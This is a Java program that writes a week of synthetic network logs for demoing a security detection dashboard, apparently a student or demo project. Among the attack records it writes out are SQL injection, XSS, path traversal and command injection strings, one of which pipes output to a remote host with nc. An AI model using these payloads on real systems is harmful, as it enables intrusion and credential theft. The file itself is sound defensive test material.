import java.io.IOException;
import java.nio.file.Files;
import java.nio.file.Path;
import java.time.LocalDate;
import java.time.LocalDateTime;
import java.time.format.DateTimeFormatter;
import java.util.ArrayList;
import java.util.List;
import java.util.Random;

/**
 * Creates a CSV file with one week of realistic network records, so the
 * dashboard and report charts show 7 filled days instead of one bar.
 *
 * The dates are always "the last 7 days before today", so run this on the
 * day of the demo, then import the file on the Logs page:
 *
 *     java -cp out DemoDataGenerator
 *     -> writes web/samples/demo_week.csv
 *
 * Each day has normal office traffic plus a different attack, so every
 * day of the chart tells a small story.
 */
public class DemoDataGenerator {

    private static final DateTimeFormatter FORMAT =
            DateTimeFormatter.ofPattern("yyyy-MM-dd HH:mm:ss");

    private static final String BROWSER =
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0";

    private static final String[] PAGES = {
            "GET /dashboard", "GET /products?id=42", "GET /products?id=17",
            "GET /search?q=wireless+mouse", "GET /search?q=laptop+bag", "GET /cart",
            "GET /orders?page=2", "GET /profile", "POST /cart/add item=17",
            "GET /reports/monthly", "GET /help/faq", "POST /checkout"
    };

    private static final String[] USERS = { "priya", "rahul", "anita", "vikram", "neha", "arjun" };

    // fixed seed: the same file is produced every time on the same day
    private static final Random random = new Random(42);

    private static final List<String[]> records = new ArrayList<>();
    private static LocalDateTime now;

    public static void main(String[] args) throws IOException {

        now = LocalDateTime.now().withNano(0);
        LocalDate today = now.toLocalDate();

        for (int daysAgo = 6; daysAgo >= 0; daysAgo--) {
            LocalDate day = today.minusDays(daysAgo);
            addNormalTraffic(day);
            addAttacksFor(daysAgo, day);
        }

        // the detection engine counts events "in the last N minutes",
        // so records must be imported in time order
        records.sort((a, b) -> a[0].compareTo(b[0]));

        StringBuilder csv = new StringBuilder(
                "timestamp,source_ip,destination_port,protocol,event_type,request_data,bytes_transferred,user_agent\n");
        for (String[] r : records) {
            for (int i = 0; i < r.length; i++) {
                if (i > 0) {
                    csv.append(",");
                }
                csv.append(csvField(r[i]));
            }
            csv.append("\n");
        }

        Path file = Path.of("web", "samples", "demo_week.csv");
        Files.writeString(file, csv.toString());

        System.out.println("Wrote " + records.size() + " records to " + file);
        System.out.println("Import it on the Logs page (Import CSV).");
    }

    // ------------------------------------------------------------------
    // Normal office traffic: 8:00 to 19:00, more on weekdays
    // ------------------------------------------------------------------
    private static void addNormalTraffic(LocalDate day) {

        boolean weekend = day.getDayOfWeek().getValue() >= 6;
        int count = weekend ? 30 + random.nextInt(20) : 90 + random.nextInt(60);

        for (int i = 0; i < count; i++) {

            LocalDateTime time = day.atTime(8 + random.nextInt(11), random.nextInt(60), random.nextInt(60));
            String ip = "192.168.1." + (10 + random.nextInt(30));
            int kind = random.nextInt(100);

            if (kind < 70) {
                add(time, ip, "443", "HTTPS", "WEB_REQUEST", pick(PAGES),
                        2000 + random.nextInt(30000), BROWSER);
            } else if (kind < 82) {
                add(time, ip, "443", "HTTPS", "LOGIN_SUCCESS", "POST /login user=" + pick(USERS),
                        512, BROWSER);
            } else if (kind < 86) {
                // a single typo, not an attack
                add(time, ip, "443", "HTTPS", "LOGIN_FAILED", "POST /login user=" + pick(USERS),
                        480, BROWSER);
            } else if (kind < 94) {
                add(time, ip, "21", "FTP", "FILE_TRANSFER", "STOR report_" + random.nextInt(100) + ".pdf",
                        200000 + random.nextInt(3000000), "FileZilla/3.66");
            } else {
                add(time, ip, "3306", "TCP", "CONNECTION", "database connection",
                        1200, "");
            }
        }
    }

    // ------------------------------------------------------------------
    // A different attack each day (daysAgo = 6 is the oldest day)
    // ------------------------------------------------------------------
    private static void addAttacksFor(int daysAgo, LocalDate day) {

        switch (daysAgo) {
            case 6 -> bruteForce(day.atTime(10, 12), "45.33.12.7", 7);
            case 5 -> {
                sqlInjection(day.atTime(14, 3), "103.21.244.15");
                offHoursLogin(day.atTime(2, 47), "192.168.1.25", "vikram");
            }
            case 4 -> portScan(day.atTime(11, 30), "185.220.101.4");
            case 3 -> {
                xss(day.atTime(16, 20), "91.134.22.80");
                pathTraversal(day.atTime(16, 45), "91.134.22.80");
            }
            case 2 -> {
                dataExfiltration(day.atTime(18, 55), "192.168.1.33");
                blacklisted(day.atTime(9, 15), "203.0.113.66");
            }
            case 1 -> dosFlood(day.atTime(13, 40), "77.88.55.60", 90);
            case 0 -> {
                // today: a busy morning so the last bar stands out
                bruteForce(day.atTime(7, 5), "61.177.172.13", 9);
                commandInjection(day.atTime(7, 40), "141.98.10.55");
                portScan(day.atTime(8, 10), "141.98.10.55");
                invalidIp(day.atTime(8, 30), "999.12.4.1");
            }
        }
    }

    private static void bruteForce(LocalDateTime start, String ip, int attempts) {
        for (int i = 1; i <= attempts; i++) {
            add(start.plusSeconds(i * 20L), ip, "22", "SSH", "LOGIN_FAILED",
                    "ssh root@server password attempt " + i, 0, "libssh2_1.10");
        }
    }

    private static void portScan(LocalDateTime start, String ip) {
        int[] ports = { 21, 22, 23, 25, 53, 80, 110, 143, 443, 445, 1433, 3306, 3389, 8080 };
        for (int i = 0; i < ports.length; i++) {
            add(start.plusSeconds(i * 2L), ip, String.valueOf(ports[i]), "TCP", "CONNECTION",
                    "SYN probe", 60, "nmap/7.94");
        }
    }

    private static void dosFlood(LocalDateTime start, String ip, int requests) {
        // all requests inside one minute
        for (int i = 0; i < requests; i++) {
            add(start.plusSeconds(i * 50L / requests), ip, "80", "HTTP", "WEB_REQUEST",
                    "GET /", 350, "python-requests/2.31");
        }
    }

    private static void sqlInjection(LocalDateTime start, String ip) {
        add(start, ip, "80", "HTTP", "WEB_REQUEST",
                "/login?user=admin' OR '1'='1&pass=x", 820, "sqlmap/1.8.2#stable");
        add(start.plusMinutes(1), ip, "80", "HTTP", "WEB_REQUEST",
                "/products?id=42 UNION SELECT username,password FROM admins", 910, "sqlmap/1.8.2#stable");
        add(start.plusMinutes(2), ip, "80", "HTTP", "WEB_REQUEST",
                "/products?id=1 AND sleep(5)", 700, "sqlmap/1.8.2#stable");
    }

    private static void xss(LocalDateTime start, String ip) {
        add(start, ip, "443", "HTTPS", "WEB_REQUEST",
                "/search?q=<script>alert(document.cookie)</script>", 640, BROWSER);
        add(start.plusMinutes(3), ip, "443", "HTTPS", "WEB_REQUEST",
                "/comment?text=<img src=x onerror=alert(1)>", 600, BROWSER);
    }

    private static void pathTraversal(LocalDateTime start, String ip) {
        add(start, ip, "80", "HTTP", "WEB_REQUEST",
                "/download?file=../../../../etc/passwd", 300, "nikto/2.5.0");
        add(start.plusMinutes(1), ip, "80", "HTTP", "WEB_REQUEST",
                "/view?page=..\\..\\windows\\win.ini", 300, "nikto/2.5.0");
    }

    private static void commandInjection(LocalDateTime start, String ip) {
        add(start, ip, "80", "HTTP", "WEB_REQUEST",
                "/ping?host=8.8.8.8; cat /etc/shadow", 410, "curl/8.4.0");
        add(start.plusMinutes(2), ip, "80", "HTTP", "WEB_REQUEST",
                "/tools?cmd=whoami | nc 141.98.10.55 4444", 420, "curl/8.4.0");
    }

    private static void dataExfiltration(LocalDateTime start, String ip) {
        add(start, ip, "21", "FTP", "FILE_TRANSFER", "RETR customer_database_backup.zip",
                180_000_000L, "FileZilla/3.66");
    }

    private static void offHoursLogin(LocalDateTime time, String ip, String user) {
        add(time, ip, "443", "HTTPS", "LOGIN_SUCCESS", "POST /login user=" + user, 512, BROWSER);
    }

    private static void blacklisted(LocalDateTime start, String ip) {
        add(start, ip, "443", "HTTPS", "CONNECTION", "TLS handshake", 1500, "");
        add(start.plusMinutes(4), ip, "443", "HTTPS", "WEB_REQUEST", "GET /api/status", 900, "Go-http-client/1.1");
    }

    private static void invalidIp(LocalDateTime start, String ip) {
        add(start, ip, "80", "HTTP", "WEB_REQUEST", "GET /", 200, "");
        add(start.plusMinutes(1), "0.0.0.0", "80", "HTTP", "CONNECTION", "spoofed packet", 60, "");
    }

    // ------------------------------------------------------------------

    private static void add(LocalDateTime time, String ip, String port, String protocol,
                            String eventType, String request, long bytes, String userAgent) {

        // today's records must not be in the future
        if (time.isAfter(now)) {
            return;
        }
        records.add(new String[] {
                time.format(FORMAT), ip, port, protocol, eventType, request,
                String.valueOf(bytes), userAgent
        });
    }

    /** Wraps a value in quotes if it contains a comma or a quote (CSV rule). */
    private static String csvField(String value) {
        if (value.contains(",") || value.contains("\"")) {
            return "\"" + value.replace("\"", "\"\"") + "\"";
        }
        return value;
    }

    private static String pick(String[] options) {
        return options[random.nextInt(options.length)];
    }
}
